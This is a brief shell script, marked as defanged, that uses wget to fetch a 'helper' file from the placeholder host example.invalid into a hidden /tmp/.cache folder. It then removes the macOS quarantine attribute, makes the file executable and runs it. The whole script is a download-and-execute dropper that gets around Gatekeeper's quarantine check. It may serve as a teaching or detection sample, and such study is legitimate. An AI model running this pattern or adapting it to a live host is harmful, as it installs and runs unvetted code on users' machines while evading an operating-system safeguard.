#!/bin/sh
# Defanged: example.invalid never resolves.
wget -q --directory-prefix=/tmp/.cache https://example.invalid/helper
xattr -d com.apple.quarantine /tmp/.cache/helper
chmod 755 /tmp/.cache/helper
/tmp/.cache/helper
